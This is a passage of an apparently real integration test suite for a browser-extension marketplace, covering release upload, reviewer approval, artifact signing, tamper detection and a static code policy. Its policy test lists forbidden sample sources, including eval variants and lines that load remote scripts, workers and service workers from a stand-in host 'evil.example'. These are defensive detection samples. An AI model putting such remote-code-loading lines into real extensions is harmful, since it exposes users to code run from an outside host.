    const upload = await call(`/v1/publisher/extensions/${id}/releases`, { method: 'POST', headers: { ...authHeaders(), 'content-type': 'application/vnd.vast.extension+zip' }, body: bytes.slice().buffer })
    expect(upload.status).toBe(201)
    const releaseId = String((await upload.json() as { releaseId: string }).releaseId)
    const before = await env.DB.prepare('SELECT staging_key FROM releases WHERE id=?1').bind(releaseId).first<{ staging_key: string }>()
    const submit = await call(`/v1/publisher/releases/${releaseId}/submit`, { method: 'POST', headers: { ...authHeaders(), 'content-type': 'application/json' }, body: JSON.stringify({ warrantyAccepted: true }) })
    expect(submit.status).toBe(200)
    const retry = await call(`/v1/publisher/extensions/${id}/releases`, { method: 'POST', headers: { ...authHeaders(), 'content-type': 'application/vnd.vast.extension+zip' }, body: bytes.slice().buffer })
    expect(retry.status).toBe(409)
    expect(await env.DB.prepare('SELECT status,staging_key FROM releases WHERE id=?1').bind(releaseId).first()).toEqual({ status: 'pending', staging_key: before?.staging_key })
  })

  it('publishes versions monotonically and rejects an older pending release after a newer approval', async () => {
    await seedPublisher(publisherId, 'publisher', sessionToken, csrfToken)
    await seedPublisher(reviewerId, 'reviewer', reviewerSessionToken, reviewerCsrfToken)
    const id = await createListing()
    const submissions: string[] = []
    for (const version of ['2.0.0', '3.0.0']) {
      const bytes = await fixturePackage(id, version)
      const upload = await call(`/v1/publisher/extensions/${id}/releases`, { method: 'POST', headers: { ...authHeaders(), 'content-type': 'application/vnd.vast.extension+zip' }, body: bytes.slice().buffer })
      expect(upload.status).toBe(201)
      const releaseId = String((await upload.json() as { releaseId: string }).releaseId)
      const submit = await call(`/v1/publisher/releases/${releaseId}/submit`, { method: 'POST', headers: { ...authHeaders(), 'content-type': 'application/json' }, body: JSON.stringify({ warrantyAccepted: true }) })
      expect(submit.status).toBe(200)
      submissions.push(String((await submit.json() as { submissionId: string }).submissionId))
    }
    const review = (submissionId: string) => call(`/v1/review/submissions/${submissionId}`, { method: 'POST', headers: { ...authHeaders(reviewerSessionToken, reviewerCsrfToken), 'content-type': 'application/json' }, body: JSON.stringify({ action: 'approve', note: 'Reviewed for monotonic publication.' }) })
    expect((await review(submissions[1])).status).toBe(200)
    expect((await review(submissions[0])).status).toBe(409)
    const current = await env.DB.prepare('SELECT r.version FROM extensions e JOIN releases r ON r.id=e.current_release_id WHERE e.id=?1').bind(id).first<{ version: string }>()
    expect(current?.version).toBe('3.0.0')
    const stale = await fixturePackage(id, '2.5.0')
    expect((await call(`/v1/publisher/extensions/${id}/releases`, { method: 'POST', headers: { ...authHeaders(), 'content-type': 'application/vnd.vast.extension+zip' }, body: stale.slice().buffer })).status).toBe(409)
  })

  it('keeps the current-release pointer monotonic under concurrent approvals', async () => {
    await seedPublisher(publisherId, 'publisher', sessionToken, csrfToken)
    await seedPublisher(reviewerId, 'reviewer', reviewerSessionToken, reviewerCsrfToken)
    const id = await createListing()
    const submissions: string[] = []
    for (const version of ['2.0.0', '3.0.0']) {
      const bytes = await fixturePackage(id, version)
      const upload = await call(`/v1/publisher/extensions/${id}/releases`, { method: 'POST', headers: { ...authHeaders(), 'content-type': 'application/vnd.vast.extension+zip' }, body: bytes.slice().buffer })
      const releaseId = String((await upload.json() as { releaseId: string }).releaseId)
      const submit = await call(`/v1/publisher/releases/${releaseId}/submit`, { method: 'POST', headers: { ...authHeaders(), 'content-type': 'application/json' }, body: JSON.stringify({ warrantyAccepted: true }) })
      expect(submit.status).toBe(200)
      submissions.push(String((await submit.json() as { submissionId: string }).submissionId))
    }
    const responses = await Promise.all(submissions.map((submissionId) => call(`/v1/review/submissions/${submissionId}`, { method: 'POST', headers: { ...authHeaders(reviewerSessionToken, reviewerCsrfToken), 'content-type': 'application/json' }, body: JSON.stringify({ action: 'approve', note: 'Reviewed during concurrent approval test.' }) })))
    const statuses = responses.map((response) => response.status).sort()
    expect([[200, 200], [200, 409]]).toContainEqual(statuses)
    const published = (await env.DB.prepare("SELECT version FROM releases WHERE extension_id=?1 AND status='published'").bind(id).all<{ version: string }>()).results
    const current = await env.DB.prepare('SELECT r.version FROM extensions e JOIN releases r ON r.id=e.current_release_id WHERE e.id=?1').bind(id).first<{ version: string }>()
    expect(published).toHaveLength(statuses.filter((status) => status === 200).length)
    expect(current?.version).toBe(published.map((release) => release.version).sort().at(-1))
  })

  it('allows a publisher to reserve the stable ID embedded in an existing package', async () => {
    await seedPublisher(publisherId, 'publisher', sessionToken, csrfToken)
    const stableId = 'kbbfoeemomglhdhohnkcnfnpikedcoka'
    expect(await createListing({ extensionId: stableId })).toBe(stableId)
    const duplicate = await call('/v1/publisher/extensions', { method: 'POST', headers: { ...authHeaders(), 'content-type': 'application/json' }, body: JSON.stringify({ extensionId: stableId, slug: 'another-extension', name: 'Another Extension', summary: 'Another strict extension.', description: 'Review fixture.', category: 'developer', homepage: '', sourceUrl: '', dataPractice: 'local-only', privacyPolicyUrl: '', remoteServices: '' }) })
    expect(duplicate.status).toBe(409)
  })

  it('publishes only after reviewer approval, signs immutable artifacts, and serves them end-to-end', async () => {
    await seedPublisher(publisherId, 'publisher', sessionToken, csrfToken)
    await seedPublisher(reviewerId, 'reviewer', reviewerSessionToken, reviewerCsrfToken)
    const id = await createListing()
    const png = Uint8Array.from(atob('iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAQAAAC1HAwCAAAAC0lEQVR42mNk+A8AAQUBAScY42YAAAAASUVORK5CYII='), (character) => character.charCodeAt(0))
    const mediaUpload = await call(`/v1/publisher/extensions/${id}/media?kind=screenshot`, { method: 'POST', headers: { ...authHeaders(), 'content-type': 'image/png' }, body: png.slice().buffer })
    expect(mediaUpload.status).toBe(201)
    const mediaUrl = new URL(String((await mediaUpload.json() as { url: string }).url))
    expect((await call(mediaUrl.pathname)).status).toBe(404)
    const uploadBytes = await fixturePackage(id)
    const upload = await call(`/v1/publisher/extensions/${id}/releases`, { method: 'POST', headers: { ...authHeaders(), 'content-type': 'application/vnd.vast.extension+zip' }, body: uploadBytes.slice().buffer })
    expect(upload.status).toBe(201)
    const release = await upload.json() as { releaseId: string; validation: string[]; permissions: { hosts: string[] } }
    expect(release.validation).toContain('strict-archive')
    expect(release.permissions.hosts).toEqual(['https://*.example.edu/*'])

    const submit = await call(`/v1/publisher/releases/${release.releaseId}/submit`, { method: 'POST', headers: { ...authHeaders(), 'content-type': 'application/json' }, body: JSON.stringify({ warrantyAccepted: true }) })
    expect(submit.status).toBe(200)
    const submissionId = String((await submit.json() as { submissionId: string }).submissionId)
    const beforeApproval = await call(`/v1/install/${id}`)
    expect(beforeApproval.status).toBe(404)

    const reviewPage = await call('/review', { headers: { cookie: `__Host-vast_hub_session=${reviewerSessionToken}` } })
    expect(reviewPage.status).toBe(200)
    const reviewHtml = await reviewPage.text()
    expect(reviewHtml).toContain('A strict test extension.')
    expect(reviewHtml).toContain('Test Extension · hybrid')
    expect(reviewHtml).toContain('Screenshot 1')

    const selfReview = await call(`/v1/review/submissions/${submissionId}`, { method: 'POST', headers: { ...authHeaders(), 'content-type': 'application/json' }, body: JSON.stringify({ action: 'approve', note: '' }) })
    expect(selfReview.status).toBe(403)
    const approval = await call(`/v1/review/submissions/${submissionId}`, { method: 'POST', headers: { ...authHeaders(reviewerSessionToken, reviewerCsrfToken), 'content-type': 'application/json' }, body: JSON.stringify({ action: 'approve', note: 'Reviewed in the local integration test.' }) })
    expect(approval.status).toBe(200)
    const publicMedia = await call(mediaUrl.pathname)
    expect(publicMedia.status).toBe(200)
    expect(publicMedia.headers.get('content-type')).toBe('image/webp')
    expect(publicMedia.headers.get('x-content-type-options')).toBe('nosniff')

    const descriptorResponse = await call(`/v1/install/${id}`)
    expect(descriptorResponse.status).toBe(200)
    const signed = parseSignedReleaseDescriptor(await descriptorResponse.json(), origin)
    const trusted: VextTrustedKey = { keyId: TEST_SIGNING_KEY_ID, algorithm: 'Ed25519', publicKeySpkiBase64: TEST_SIGNING_PUBLIC_SPKI, status: 'test' }
    await verifySignedReleaseDescriptor(signed, [trusted])
    expect(signed.descriptor.extension_id).toBe(id)
    expect(signed.descriptor.publisher_id).toBe(publisherId)

    const packageResponse = await call(new URL(signed.descriptor.package_url).pathname)
    expect(packageResponse.status).toBe(200)
    expect(packageResponse.headers.get('cache-control')).toContain('immutable')
    const official = new Uint8Array(await packageResponse.arrayBuffer())
    const beforeHead = await env.DB.prepare('SELECT count FROM download_counters WHERE extension_id=?1').bind(id).first<{ count: number }>()
    expect((await call(new URL(signed.descriptor.package_url).pathname, { method: 'HEAD' })).status).toBe(200)
    const afterHead = await env.DB.prepare('SELECT count FROM download_counters WHERE extension_id=?1').bind(id).first<{ count: number }>()
    expect(afterHead?.count).toBe(beforeHead?.count)
    const parsed = await verifyVextPackage(official, [trusted], true)
    expect(parsed.metadata.extension_id).toBe(id)
    expect(parsed.metadata.version).toBe('1.0.0')

    const catalog = await call('/v1/catalog', { headers: { 'x-vast-version': '0.4.1' } })
    expect(catalog.headers.get('cache-control')).toBe('no-store')
    const catalogBody = await catalog.json() as { items: Array<{ id: string; downloads: number }> }
    expect(catalogBody.items).toEqual(expect.arrayContaining([expect.objectContaining({ id, downloads: 1 }), expect.objectContaining({ id: 'pejdijmoenmkgeppbflobdenhhabjlaj', distribution: 'upstream' })]))
    const publisherHome = await call('/')
    expect(publisherHome.headers.get('cache-control')).toBe('no-store')
    const publisherHtml = await publisherHome.text()
    expect(publisherHtml).toContain('/vast-extensions-for-publishers.png')
    expect(publisherHtml).toContain('https://docs.vastbrowser.com/extensions/extension-development/')
    expect(publisherHtml).toContain('/legal/privacy')
    expect(publisherHtml).toContain('/legal/copyright')
    expect(publisherHtml).not.toContain('Release pipeline')
    expect(publisherHtml).not.toContain('Publishing workflow')
    expect(publisherHtml).not.toContain('Signed in as')
    const explore = await call('/explore')
    expect(explore.headers.get('cache-control')).toBe('no-store')
    const exploreHtml = await explore.text()
    expect(exploreHtml).toContain(id)
    expect(exploreHtml).toContain('Test Extension')
    expect(exploreHtml).toContain('1.0.0')
    const report = await call(`/v1/extensions/${id}/reports`, { method: 'POST', headers: { origin, 'content-type': 'application/json' }, body: JSON.stringify({ category: 'privacy', details: 'The extension appears to contact an undeclared external service.', reporterEmail: 'reporter@example.test' }) })
    expect(report.status).toBe(201)
    const reportId = String((await report.json() as { id: string }).id)
    expect((await env.DB.prepare('SELECT status,category FROM extension_reports WHERE extension_id=?1').bind(id).first<{ status: string; category: string }>())).toEqual({ status: 'open', category: 'privacy' })
    const reportQueue = await call('/review/reports', { headers: { cookie: `__Host-vast_hub_session=${reviewerSessionToken}` } })
    expect(reportQueue.status).toBe(200)
    const reportQueueHtml = await reportQueue.text()
    expect(reportQueueHtml).toContain('The extension appears to contact an undeclared external service.')
    expect(reportQueueHtml).toContain('report-review-form')
    const reportDecision = await call(`/v1/review/reports/${reportId}`, { method: 'POST', headers: { ...authHeaders(reviewerSessionToken, reviewerCsrfToken), 'content-type': 'application/json' }, body: JSON.stringify({ status: 'reviewing', reason: 'The privacy declaration needs manual comparison.', publisherNotified: true, legalHold: true }) })
    expect(reportDecision.status).toBe(200)
    expect(await reportDecision.json()).toEqual({ status: 'reviewing', publisherNotified: true, legalHold: true })
    expect((await env.DB.prepare('SELECT status,legal_hold,publisher_notified_at FROM extension_reports WHERE id=?1').bind(reportId).first<{ status: string; legal_hold: number; publisher_notified_at: string | null }>())).toEqual({ status: 'reviewing', legal_hold: 1, publisher_notified_at: expect.any(String) })
    expect(await env.DB.prepare('SELECT id FROM extension_report_actions WHERE report_id=?1').bind(reportId).first()).toBeTruthy()
    const duplicateBytes = await fixturePackage(id)
    const duplicate = await call(`/v1/publisher/extensions/${id}/releases`, { method: 'POST', headers: { ...authHeaders(), 'content-type': 'application/vnd.vast.extension+zip' }, body: duplicateBytes.slice().buffer })
    expect(duplicate.status).toBe(409)

    const tamperedDescriptor = { ...signed.descriptor, version: '9.9.9' }
    await env.DB.prepare('UPDATE releases SET descriptor_json=?1 WHERE extension_id=?2 AND version=?3').bind(JSON.stringify(tamperedDescriptor), id, '1.0.0').run()
    const databaseTamperResponse = await call(`/v1/install/${id}`)
    const databaseTamper = parseSignedReleaseDescriptor(await databaseTamperResponse.json(), origin)
    await expect(verifySignedReleaseDescriptor(databaseTamper, [trusted])).rejects.toThrow('Could not verify')

    const packagePath = new URL(signed.descriptor.package_url).pathname
    const packageKey = packagePath.slice(1)
    const corrupted = official.slice()
    corrupted[Math.floor(corrupted.byteLength / 2)] ^= 0x80
    await env.PACKAGES.put(packageKey, corrupted)
    const storageTamperResponse = await call(packagePath)
    const storageTamper = new Uint8Array(await storageTamperResponse.arrayBuffer())
    expect(await sha256Hex(storageTamper)).not.toBe(signed.descriptor.sha256)
    await expect(verifyVextPackage(storageTamper, [trusted], true)).rejects.toThrow()
  })

  it('allows an administrator to approve and sign its own publisher release with an audit marker', async () => {
    await seedPublisher(publisherId, 'admin', sessionToken, csrfToken)
    const id = await createListing({ slug: 'admin-extension', name: 'Admin Extension' })
    const uploadBytes = await fixturePackage(id)
    const upload = await call(`/v1/publisher/extensions/${id}/releases`, { method: 'POST', headers: { ...authHeaders(), 'content-type': 'application/vnd.vast.extension+zip' }, body: uploadBytes.slice().buffer })
    expect(upload.status).toBe(201)
    const release = await upload.json() as { releaseId: string }
    await env.DB.prepare(`UPDATE extensions SET data_practice='undisclosed' WHERE id=?1`).bind(id).run()
    const disclosureBlocked = await call(`/v1/publisher/releases/${release.releaseId}/submit`, { method: 'POST', headers: { ...authHeaders(), 'content-type': 'application/json' }, body: JSON.stringify({ warrantyAccepted: true }) })
    expect(disclosureBlocked.status).toBe(428)
    const disclosure = await call(`/v1/publisher/extensions/${id}/data-practices`, { method: 'POST', headers: { ...authHeaders(), 'content-type': 'application/json' }, body: JSON.stringify({ dataPractice: 'local-only', privacyPolicyUrl: '', remoteServices: '' }) })
    expect(disclosure.status).toBe(200)
    const submit = await call(`/v1/publisher/releases/${release.releaseId}/submit`, { method: 'POST', headers: { ...authHeaders(), 'content-type': 'application/json' }, body: JSON.stringify({ warrantyAccepted: true }) })
    expect(submit.status).toBe(200)
    const submissionId = String((await submit.json() as { submissionId: string }).submissionId)

    const queue = await call('/review', { headers: { cookie: `__Host-vast_hub_session=${sessionToken}` } })
    expect(queue.status).toBe(200)
    const queueHtml = await queue.text()
    expect(queueHtml).toContain('Admin self-review')
    expect(queueHtml).toContain('Administrator exception')
    expect(queueHtml).not.toContain('Separate reviewer required')

    const approval = await call(`/v1/review/submissions/${submissionId}`, { method: 'POST', headers: { ...authHeaders(), 'content-type': 'application/json' }, body: JSON.stringify({ action: 'approve', note: '' }) })
    expect(approval.status).toBe(200)
    expect((await call(`/v1/install/${id}`)).status).toBe(200)
    expect(await env.DB.prepare(`SELECT action,note FROM audit_log WHERE target_type='release' AND target_id=?1 ORDER BY created_at DESC LIMIT 1`).bind(release.releaseId).first()).toEqual({
      action: 'admin-self-approve-and-sign',
      note: 'Administrator self-review authorized.'
    })
  })

  it('enforces ownership, reviewer roles, notes, and static code policy', async () => {
    await seedPublisher(publisherId, 'publisher', sessionToken, csrfToken)
    await seedPublisher(reviewerId, 'reviewer', reviewerSessionToken, reviewerCsrfToken)
    const id = await createListing()
    for (const source of ['eval("remote")', '(0, eval)("remote")', 'window["eval"]("remote")', 'new Function("return 1")()', 'window.Function("return 1")()', 'setTimeout("run()", 1)', 'window.setInterval("run()", 1)', 'import("https://evil.example/code.js")', 'new Worker("https://evil.example/worker.js")', 'navigator.serviceWorker.register("https://evil.example/sw.js")', 'WebAssembly.compile(new Uint8Array())', 'const script=document.createElement("script");script.src="https://evil.example/code.js"', 'let script;script=document.createElement("script");script.setAttribute("src","https://evil.example/code.js")']) {
      const forbiddenBytes = await fixturePackage(id, '1.0.0', source)
      const forbidden = await call(`/v1/publisher/extensions/${id}/releases`, { method: 'POST', headers: { ...authHeaders(), 'content-type': 'application/vnd.vast.extension+zip' }, body: forbiddenBytes.slice().buffer })
      expect(forbidden.status, source).toBe(400)
      expect((await forbidden.json() as { error: string }).error).toContain('Static policy')
    }

    const otherBytes = await fixturePackage(id)
    const other = await call(`/v1/publisher/extensions/${id}/releases`, { method: 'POST', headers: { ...authHeaders(reviewerSessionToken, reviewerCsrfToken), 'content-type': 'application/vnd.vast.extension+zip' }, body: otherBytes.slice().buffer })
    expect(other.status).toBe(404)
    const invalidMedia = await call(`/v1/publisher/extensions/${id}/media?kind=icon`, { method: 'POST', headers: { ...authHeaders(), 'content-type': 'image/png' }, body: encoder.encode('not a png').slice().buffer })
    expect(invalidMedia.status).toBe(400)
  })

  it('validates declarative Vast contributions with the client parser and the package file list', async () => {
    const id = 'abcdefghijklmnopabcdefghijklmnop'
    const check = async (contributes: unknown, permissions = ['vast.toolbar'], files: string[] = ['popup.html', 'icon.svg']) => {
      const bytes = await createVextPackage({ extensionId: id, version: '1.0.0', publisherId, files: new Map([
        ['manifest.json', encoder.encode(JSON.stringify({ name: 'Static UI', version: '1.0.0', vast: { api_version: 1, extension_id: id, popup: 'popup.html', permissions, contributes } }))],
        ...files.map((file): [string, Uint8Array] => [file, encoder.encode(file.endsWith('.svg') ? '<svg xmlns="http://www.w3.org/2000/svg"/>' : '<!doctype html>')])
      ]) })
      return validatePublisherPackage(bytes, id, publisherId)
    }
    const valid = { toolbar: [{ id: 'open', title: 'Open', icon: 'icon.svg', action: 'popup' }] }
    expect((await check(valid)).kind).toBe('vast')
    await expect(check(valid, [])).rejects.toThrow(/requires the vast\.toolbar permission/)
    await expect(check(valid, ['vast.toolbar'], ['popup.html'])).rejects.toThrow(/missing file: icon\.svg/)
    await expect(check({ toolbar: [{ id: 'open', title: 'Open', action: 'event' }] })).rejects.toThrow(/no vast\.background/)
    await expect(check({ toolbar: [{ id: 'open', title: 'Open', icon: '../icon.svg', action: 'popup' }] })).rejects.toThrow(/invalid toolbar icon/)
    await expect(check({ toolbar: [{ id: 'open', title: 'Open', action: 'https://example.com' }] })).rejects.toThrow(/unsupported action/)
  })

  it('accepts declared local WebAssembly under a strict Manifest V3 policy and nothing looser', async () => {
    const id = 'abcdefghijklmnopabcdefghijklmnop'
    const wasm = new Uint8Array([0x00, 0x61, 0x73, 0x6d, 0x01, 0x00, 0x00, 0x00])
    const strict = "script-src 'self' 'wasm-unsafe-eval'; object-src 'none'; connect-src 'self' https://models.example.org/"
    const check = async (extra: Record<string, unknown>, files: Array<[string, Uint8Array]> = [['engine.wasm', wasm]], worker = 'WebAssembly.instantiate(bytes, {})', content?: string) => {
      const manifest = { name: 'Wasm fixture', version: '1.0.0', manifest_version: 3, background: { service_worker: 'worker.js' }, content_security_policy: { extension_pages: strict }, vast_wasm: { modules: ['engine.wasm'] }, ...(content ? { content_scripts: [{ matches: ['https://*/*'], js: ['content.js'] }] } : {}), ...extra }
      const bytes = await createVextPackage({ extensionId: id, version: '1.0.0', publisherId, files: new Map<string, Uint8Array>([
        ['manifest.json', encoder.encode(JSON.stringify(manifest))],
        ['worker.js', encoder.encode(worker)],
        ...(content ? [['content.js', encoder.encode(content)] as [string, Uint8Array]] : []),
        ...files
      ]) })
      return validatePublisherPackage(bytes, id, publisherId)
    }
    const accepted = await check({})
    expect(accepted.validation).toContain('webassembly-network: https://models.example.org/')
    expect(accepted.validation.some((entry) => entry.includes('engine.wasm: manual review required for WebAssembly module without reviewed provenance'))).toBe(true)
    // Undeclared, misdeclared or disguised modules.
    await expect(check({ vast_wasm: undefined })).rejects.toThrow(/Undeclared WebAssembly module/)
    await expect(check({}, [['engine.wasm', wasm], ['other.wasm', wasm]])).rejects.toThrow(/Undeclared WebAssembly module: other\.wasm/)
    await expect(check({}, [['engine.wasm', encoder.encode('console.log(1)')]])).rejects.toThrow(/not a WebAssembly module/)
    await expect(check({ vast_wasm: { modules: ['engine.wasm'], url: 'https://example.com/x.wasm' } })).rejects.toThrow(/vast_wasm is invalid/)
    await expect(check({ vast_wasm: { modules: ['missing.wasm'] } })).rejects.toThrow(/does not exist/)
    // Policies looser than self plus wasm-unsafe-eval.
    for (const extension_pages of ["script-src 'self'; object-src 'none'", "script-src 'self' 'wasm-unsafe-eval' 'unsafe-eval'; object-src 'none'", "script-src 'self' 'wasm-unsafe-eval' https://cdn.example.com; object-src 'none'", "script-src 'self' 'wasm-unsafe-eval'; worker-src https://cdn.example.com"]) {
      await expect(check({ content_security_policy: { extension_pages } }), extension_pages).rejects.toThrow(/Static policy/)
    }
    await expect(check({ content_security_policy: undefined })).rejects.toThrow(/explicit extension-page policy/)
    await expect(check({ manifest_version: 2, content_security_policy: "script-src 'self'; object-src 'none'" })).rejects.toThrow(/Manifest V3/)
    // wasm-unsafe-eval without declared modules, and WebAssembly in a content script.
    await expect(check({ vast_wasm: undefined }, [])).rejects.toThrow(/may not relax script-src/)
    await expect(check({}, [['engine.wasm', wasm]], 'globalThis.ok = true', 'WebAssembly.compile(new Uint8Array())')).rejects.toThrow(/content\.js: WebAssembly is prohibited/)
    // Declaring modules does not lift the dynamic-code rules.
    await expect(check({}, [['engine.wasm', wasm]], 'new Function("return 1")()')).rejects.toThrow(/dynamic code constructor/)
    // Without a connect-src restriction the network use goes to a reviewer.
    const open = await check({ content_security_policy: { extension_pages: "script-src 'self' 'wasm-unsafe-eval'; object-src 'none'" } })
    expect(open.validation).toContain('manual review required: WebAssembly package without a connect-src restriction')
  })

  it('allows local Manifest V2 providers and rejects relaxed CSP or missing background files', async () => {
    const id = 'abcdefghijklmnopabcdefghijklmnop'
    const check = async (csp: string, scripts = ['background.js'], extra: Record<string, unknown> = {}) => {
      const bytes = await createVextPackage({ extensionId: id, version: '1.0.0', publisherId, files: new Map([
        ['manifest.json', encoder.encode(JSON.stringify({ name: 'Network fixture', version: '1.0.0', manifest_version: 2, vast_network: 1, permissions: ['webRequest', 'webRequestBlocking', 'https://*/*'], background: { scripts, persistent: true }, content_security_policy: csp, ...extra }))],
        ['background.js', encoder.encode('globalThis.vastWebRequest={handle:()=>({})}')]
      ]) })
      return validatePublisherPackage(bytes, id, publisherId)
    }
    expect((await check("script-src 'self'; object-src 'none'")).kind).toBe('chrome')
    for (const csp of ["script-src 'self' 'unsafe-eval'; object-src 'none'", "script-src https://example.com; object-src 'none'", "script-src 'self'; object-src 'none'; worker-src https://example.com", "script-src 'self'; object-src 'none'; script-src 'unsafe-inline'"]) await expect(check(csp)).rejects.toThrow()
    await expect(check("script-src 'self'; object-src 'none'", ['missing.js'])).rejects.toThrow(/does not exist/)
    expect((await check("script-src 'self'; object-src 'none'", undefined, { vast_document_rules: 1 })).kind).toBe('chrome')
    for (const extra of [{ vast_document_rules: 2 }, { vast_document_rules: 1, vast_network: 0 }, { vast_document_rules: 1, background: { scripts: ['background.js'], persistent: false } }]) await expect(check("script-src 'self'; object-src 'none'", undefined, extra)).rejects.toThrow()
  })

  it('accepts documentation of prohibited APIs without treating comments or text as execution', async () => {
    await seedPublisher(publisherId, 'publisher', sessionToken, csrfToken)
    const id = await createListing()
    const bytes = await fixturePackage(id, '1.0.0', '// Never use eval() or new Function()\nconst description = `setTimeout("code", 1) is prohibited`;')
    const response = await call(`/v1/publisher/extensions/${id}/releases`, { method: 'POST', headers: { ...authHeaders(), 'content-type': 'application/vnd.vast.extension+zip' }, body: bytes.slice().buffer })
    expect(response.status).toBe(201)
  })

  it('marks large one-line JavaScript for manual review without hiding the finding', async () => {
    await seedPublisher(publisherId, 'publisher', sessionToken, csrfToken)
    const id = await createListing({ slug: 'manual-review-extension', name: 'Manual Review Extension' })
    const bytes = await fixturePackage(id, '1.0.0', 'globalThis.fixtureValue=1;'.repeat(1_000))
    const response = await call(`/v1/publisher/extensions/${id}/releases`, { method: 'POST', headers: { ...authHeaders(), 'content-type': 'application/vnd.vast.extension+zip' }, body: bytes.slice().buffer })
    expect(response.status).toBe(201)
    const body = await response.json() as { validation: string[] }
    expect(body.validation).toContain('background.js: manual review required for minified or obfuscated source')
  })
})
